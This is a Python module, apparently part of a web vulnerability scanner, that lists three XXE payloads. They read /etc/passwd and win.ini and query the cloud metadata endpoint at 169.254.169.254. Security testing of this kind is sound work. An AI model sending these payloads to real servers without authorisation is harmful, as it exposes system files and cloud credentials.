# payloads/xxe.py
"""
XXE payloads (safe). These rely on the server parsing XML and reflecting entity content.
Often requires Content-Type: text/xml and POST in the scanner request logic.
"""

xxe_payloads = [
    # Local file probe (Linux)
    """<?xml version="1.0"?>
    <!DOCTYPE foo [ <!ELEMENT foo ANY >
    <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
    <foo>&xxe;</foo>""",

    # Local file probe (Windows)
    """<?xml version="1.0"?>
    <!DOCTYPE foo [ <!ELEMENT foo ANY >
    <!ENTITY xxe SYSTEM "file:///c:/windows/win.ini"> ]>
    <foo>&xxe;</foo>""",

    # Cloud metadata endpoints
    """<?xml version="1.0"?>
    <!DOCTYPE foo [ <!ELEMENT foo ANY >
    <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/"> ]>
    <foo>&xxe;</foo>""",
]
